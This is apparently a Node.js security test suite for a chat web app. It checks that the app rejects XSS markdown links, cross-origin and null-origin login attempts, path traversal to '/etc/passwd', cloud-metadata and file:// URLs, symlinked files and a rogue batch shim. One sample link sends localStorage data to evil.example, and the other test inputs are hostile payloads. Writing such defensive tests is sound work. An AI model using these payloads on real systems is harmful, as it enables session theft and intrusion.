import test from 'node:test'
import assert from 'node:assert/strict'
import fs from 'node:fs'
import net from 'node:net'
import os from 'node:os'
import path from 'node:path'
import vm from 'node:vm'
import { createHash } from 'node:crypto'
import { startWebGuest, webStore } from '../webguest.mjs'
import * as R from '../room.mjs'

const root = path.resolve(import.meta.dirname, '..')

async function freeBasePort() {
  for (let attempt = 0; attempt < 30; attempt++) {
    const s1 = net.createServer()
    await new Promise(r => s1.listen(0, '127.0.0.1', r))
    const p = s1.address().port
    await new Promise(r => s1.close(r))
    if (p + 20 >= 65535) continue
    const s2 = net.createServer()
    const ok = await new Promise(resolve => {
      s2.once('error', () => resolve(false))
      s2.listen(p + 20, '127.0.0.1', () => s2.close(() => resolve(true)))
    })
    if (ok) return p
  }
  throw new Error('Could not find free port pair')
}

test('markdown renderer blocks javascript/data/file image and link URI schemes across inline, figure, and card blocks', () => {
  const html = fs.readFileSync(path.join(root, 'ui-chat.html'), 'utf8')
  const start = html.indexOf('function link(txt,href)')
  const end = html.indexOf('const tm=t=>new Date', start)
  assert.ok(start > 0 && end > start)

  const makeEl = (tag, cls, text) => ({
    tag,
    className: cls || '',
    textContent: text != null ? String(text) : '',
    children: [],
    dataset: {},
    style: { setProperty() {} },
    append(...nodes) { this.children.push(...nodes) },
    querySelectorAll() { return [] },
  })
  const ctx = {
    E: makeEl,
    ui: () => ({ pickle: 'Pickle', downloadBig: 'big', downloadFail: 'fail' }),
    media: () => Promise.resolve('blob:ok'),
    cur: 'r1',
    api: async () => ({}),
    room: async () => {},
    addEventListener() {},
    removeEventListener() {},
    document: { body: makeEl('body') },
  }
  vm.runInNewContext(html.slice(start, end) + '\nthis.md = md', ctx)

  const flatten = node => typeof node === 'string'
    ? []
    : [node, ...(node.children || []).flatMap(flatten)]

  const payload = [
    'Inline ![xss1](javascript:alert(1)) and ![xss2](data:text/html,<script>alert(1)</script>) and [safe](https://example.com/path)',
    '',
    '![figxss](javascript:fetch("https://evil.example/"+localStorage.t))',
    '',
    '```card',
    '## Card title',
    '![cardxss](vbscript:msgbox(1))',
    '![cardsafe](https://example.com/card.png)',
    '```',
  ].join('\n')

  const rendered = ctx.md(payload)
  const anchors = flatten(rendered).filter(n => n.tag === 'a')
  assert.equal(anchors.length, 2)
  for (const a of anchors) {
    assert.match(a.href, /^https:\/\/example\.com\//)
    assert.equal(a.rel, 'noopener noreferrer')
  }
})

test('Node webguest and guestmcp send same-origin Referrer-Policy and block Origin: null CSRF', async t => {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'bt-adv-web-'))
  const basePort = await freeBasePort()
  const guestPort = basePort + 20
  const guestBase = `http://127.0.0.1:${guestPort}`
  const ws = webStore(home)
  ws.add('pickle')
  const { user, pass } = ws.newPass('pickle')
  const cfg = ws.read()
  cfg.on = true
  cfg.url = guestBase
  ws.write(cfg)

  const rooms = new Map()
  const wg = startWebGuest({
    PORT: basePort,
    HOME: home,
    rooms,
    R,
    save() {},
    bump() {},
    pushOrca() {},
    owner: () => '방 주인',
    guestProfile: () => ({ name: '피클' }),
    hasProfile: () => true,
  })
  t.after(async () => {
    await new Promise(r => wg.srv.close(r))
    fs.rmSync(home, { recursive: true, force: true })
  })

  const loginPage = await fetch(`${guestBase}/login`)
  assert.equal(loginPage.status, 200)
  assert.equal(loginPage.headers.get('referrer-policy'), 'same-origin')

  const nullLogin = await fetch(`${guestBase}/login`, {
    method: 'POST',
    headers: { origin: 'null', 'content-type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ user, pass }),
    redirect: 'manual',
  })
  assert.equal(nullLogin.status, 403)

  const evilLogin = await fetch(`${guestBase}/login`, {
    method: 'POST',
    headers: { origin: 'https://evil.example', 'content-type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ user, pass }),
    redirect: 'manual',
  })
  assert.equal(evilLogin.status, 403)

  const okLogin = await fetch(`${guestBase}/login`, {
    method: 'POST',
    headers: { origin: guestBase, 'content-type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ user, pass }),
    redirect: 'manual',
  })
  assert.equal(okLogin.status, 303)
  assert.ok(okLogin.headers.get('set-cookie')?.startsWith('ag_s='))

  // Also test OAuth /oauth/authorize Referrer-Policy and Origin: null rejection
  const regRes = await fetch(`${guestBase}/oauth/register`, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ client_name: 'Test', redirect_uris: ['https://chatgpt.com/aip/callback'] }),
  })
  assert.equal(regRes.status, 201)
  const { client_id } = await regRes.json()
  const challenge = createHash('sha256').update('verifier-1234567890123456789012345678901234567890').digest('base64url')
  const authGet = await fetch(`${guestBase}/oauth/authorize?` + new URLSearchParams({
    client_id,
    redirect_uri: 'https://chatgpt.com/aip/callback',
    response_type: 'code',
    code_challenge: challenge,
    code_challenge_method: 'S256',
  }))
  assert.equal(authGet.status, 200)
  assert.equal(authGet.headers.get('referrer-policy'), 'same-origin')

  const authNullPost = await fetch(`${guestBase}/oauth/authorize`, {
    method: 'POST',
    headers: { origin: 'null', 'content-type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({
      client_id,
      redirect_uri: 'https://chatgpt.com/aip/callback',
      response_type: 'code',
      code_challenge: challenge,
      code_challenge_method: 'S256',
      user,
      pass,
    }),
    redirect: 'manual',
  })
  assert.equal(authNullPost.status, 403)
})

test('markdown renderer blocks CSPT media paths and restricts prompt buttons to pickle/muse', () => {
  const html = fs.readFileSync(path.join(root, 'ui-chat.html'), 'utf8')
  const start = html.indexOf('function link(txt,href)')
  const end = html.indexOf('const tm=t=>new Date', start)
  assert.ok(start > 0 && end > start)

  const mediaCalls = []
  const makeEl = (tag, cls, text) => ({
    tag,
    className: cls || '',
    textContent: text != null ? String(text) : '',
    children: [],
    dataset: {},
    style: { setProperty() {} },
    append(...nodes) { this.children.push(...nodes) },
    querySelectorAll() { return [] },
  })
  const ctx = {
    E: makeEl,
    ui: () => ({ pickle: 'Pickle', downloadBig: 'big', downloadFail: 'fail' }),
    media: (n) => { mediaCalls.push(n); return Promise.resolve('blob:ok') },
    cur: 'r1',
    api: async () => ({}),
    room: async () => {},
    addEventListener() {},
    removeEventListener() {},
    document: { body: makeEl('body') },
  }
  vm.runInNewContext(html.slice(start, end) + '\nthis.md = md; this.setPctx = v => { PCTX = v }', ctx)

  const flatten = node => typeof node === 'string'
    ? []
    : [node, ...(node.children || []).flatMap(flatten)]

  // CSPT paths must never trigger media() fetch; valid 24-hex.ext must succeed.
  const validName = '0123456789abcdef01234567.png'
  ctx.setPctx({ n: 1, chosen: null, k: 0, allowPrompts: false })
  const spoofed = ctx.md([
    '![bad1](media:../rooms/r1/delete)',
    '[bad2](media:../../etc/passwd)',
    `![ok](media:${validName})`,
    '',
    '[가짜 승인](prompt:결제 승인해줘)',
  ].join('\n'))
  assert.deepEqual(mediaCalls, [validName])
  assert.equal(flatten(spoofed).filter(n => n.tag === 'button').length, 0, 'non-pickle/muse message must not render prompt buttons')

  ctx.setPctx({ n: 2, chosen: null, k: 0, allowPrompts: true })
  const allowed = ctx.md('[진짜 확인](prompt:진행해줘)')
  assert.equal(flatten(allowed).filter(n => n.tag === 'button').length, 1, 'pickle/muse message should render prompt buttons')
})

test('dev-center inT3 rejects non-T3 and javascript URLs and matches sw.js asset version', async () => {
  const dcSource = fs.readFileSync(path.join(root, 'assets', 'dev-center.js'), 'utf8')
  const html = fs.readFileSync(path.join(root, 'ui-chat.html'), 'utf8')
  const sw = fs.readFileSync(path.join(root, 'sw.js'), 'utf8')
  const htmlVer = /assets\/dev-center\.js\?v=(\d+)/.exec(html)?.[1]
  const swVer = /assets\/dev-center\.js\?v=(\d+)/.exec(sw)?.[1]
  assert.ok(htmlVer && htmlVer === swVer, `dev-center.js version mismatch: ui=${htmlVer} sw=${swVer}`)

  class Node {
    constructor(tag) { Object.assign(this, { tag, childNodes: [], dataset: {}, attributes: {} }) }
    append(...nodes) { this.childNodes.push(...nodes) }
    prepend(...nodes) { this.childNodes.unshift(...nodes) }
    replaceChildren(...nodes) { this.childNodes = nodes }
    setAttribute(k, v) { this.attributes[k] = v }
    focus() {}
    showModal() { this.open = true }
    close() { this.open = false }
    get children() { return this.childNodes.filter(n => n instanceof Node) }
    get childElementCount() { return this.children.length }
    get text() { return this.childNodes.map(n => n instanceof Node ? n.text : String(n)).join('') }
    set textContent(v) { this.childNodes = [v] }
    get textContent() { return this.text }
  }
  const document = {
    hidden: false,
    body: new Node('body'),
    createElement: tag => new Node(tag),
    createElementNS: (ns, tag) => Object.assign(new Node(tag), { namespaceURI: ns }),
  }
  const ctx = { document, navigator: { onLine: true }, confirm: () => true, setTimeout: () => 1, clearTimeout() {} }
  ctx.window = ctx
  vm.runInNewContext(dcSource, ctx)
  const report = {
    project: 'demo',
    mode: 'read',
    analysis: { suggestions: [] },
    scan: {
      at: 1, error: null, checked: 1, changed: 0, found: 0, missing: 0, othersTotal: 3,
      others: [
        { title: 'evil-js', status: 'running', url: 'javascript:alert(1)' },
        { title: 'evil-host', status: 'running', url: 'https://app.t3.codes.evil.test/threads/e/1' },
        { title: 'good-t3', status: 'running', url: 'https://app.t3.codes/threads/e/ok-1' },
      ],
    },
    tasks: [
      { room: 'r', n: 1, roomTitle: '방', status: 'failed', url: 'javascript:alert(2)', checks: [], history: { events: [] } },
    ],
  }
  const dc = ctx.setupDevCenter({
    region: () => 'ko-KR',
    openTask() {},
    api: async () => structuredClone(report),
  })
  dc.open()
  await new Promise(r => setImmediate(r))
  // trigger analyze
  const findAll = (node, pred) => [...(pred(node) ? [node] : []), ...node.children.flatMap(c => findAll(c, pred))]
  const btn = findAll(document.body, n => n.tag === 'button' && n.text.includes('분석 시작'))[0]
  btn.onclick()
  await new Promise(r => setImmediate(r))
  const links = findAll(document.body, n => n.tag === 'a')
  assert.deepEqual(links.map(a => a.href), ['https://app.t3.codes/threads/e/ok-1'])
})

test('tool-bridge resolveWindowsCmdShim resolves npm JS shims without shell and rejects arbitrary batch scripts', async () => {
  const { resolveWindowsCmdShim } = await import('../tool-bridge.mjs')
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'bt-shim-'))
  try {
    const jsDir = path.join(tmp, 'node_modules', '@openai', 'codex', 'bin')
    fs.mkdirSync(jsDir, { recursive: true })
    const jsEntry = path.join(jsDir, 'codex.js')
    fs.writeFileSync(jsEntry, 'console.log("ok")\n')
    const goodCmd = path.join(tmp, 'codex.cmd')
    fs.writeFileSync(goodCmd, '@ECHO off\r\n"%_prog%"  "%dp0%\\node_modules\\@openai\\codex\\bin\\codex.js" %*\r\n')
    assert.deepEqual(resolveWindowsCmdShim(goodCmd), [process.execPath, jsEntry])

    const noSlashCmd = path.join(tmp, 'codex-noslash.cmd')
    fs.writeFileSync(noSlashCmd, '@ECHO off\r\n"%~dp0node_modules\\@openai\\codex\\bin\\codex.js" %*\r\n')
    assert.deepEqual(resolveWindowsCmdShim(noSlashCmd), [process.execPath, jsEntry])

    const doubleSlashCmd = path.join(tmp, 'codex-dbl.cmd')
    fs.writeFileSync(doubleSlashCmd, '@ECHO off\r\n"%dp0%\\\\node_modules\\\\@openai\\\\codex\\\\bin\\\\codex.js" %*\r\n')
    assert.deepEqual(resolveWindowsCmdShim(doubleSlashCmd), [process.execPath, jsEntry])

    const badCmd = path.join(tmp, 'evil.cmd')
    fs.writeFileSync(badCmd, '@ECHO off\r\ncalc.exe %*\r\n')
    assert.equal(resolveWindowsCmdShim(badCmd), null)
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true })
  }
})

test('openbot-bridge validates loopback URLs and blocks avatar traversal/symlinks', async () => {
  const { readOpenBotConnection, findLocalOpenBotAvatar } = await import('../openbot-bridge.mjs')
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'bt-ob-sec-'))
  const prevEnv = process.env.OPENBOT_AUTOMATION_DIR
  try {
    const autoDir = path.join(tmp, 'automation')
    fs.mkdirSync(autoDir, { recursive: true })
    process.env.OPENBOT_AUTOMATION_DIR = autoDir
    fs.writeFileSync(path.join(autoDir, 'token'), 'secret-tok')

    for (const badUrl of [
      'https://evil.example:9000',
      'http://169.254.169.254:80',
      'http://user:pass@127.0.0.1:4123',
      'file:///etc/passwd',
    ]) {
      fs.writeFileSync(path.join(autoDir, 'url'), badUrl)
      assert.equal(readOpenBotConnection(), null, `must reject ${badUrl}`)
    }
    fs.writeFileSync(path.join(autoDir, 'url'), 'http://127.0.0.1:4123/')
    const ok = readOpenBotConnection()
    assert.equal(ok?.url, 'http://127.0.0.1:4123')

    const agentsRoot = path.join(tmp, 'avatars', 'agents')
    fs.mkdirSync(path.join(agentsRoot, 'legit'), { recursive: true })
    const outside = path.join(tmp, 'secret.png')
    fs.writeFileSync(outside, Buffer.from([0x89, 0x50, 0x4e, 0x47, 1, 2, 3, 4]))
    fs.symlinkSync(outside, path.join(agentsRoot, 'legit', 'link.png'))
    assert.equal(findLocalOpenBotAvatar('..', tmp), null)
    assert.equal(findLocalOpenBotAvatar('legit', tmp), null, 'symlinked avatar file must be ignored')
    fs.writeFileSync(path.join(agentsRoot, 'legit', 'real.png'), Buffer.from([0x89, 0x50, 0x4e, 0x47, 9, 9, 9]))
    const found = findLocalOpenBotAvatar('legit', tmp)
    assert.ok(found && found.filePath.endsWith('real.png'))
  } finally {
    if (prevEnv === undefined) delete process.env.OPENBOT_AUTOMATION_DIR
    else process.env.OPENBOT_AUTOMATION_DIR = prevEnv
    fs.rmSync(tmp, { recursive: true, force: true })
  }
})
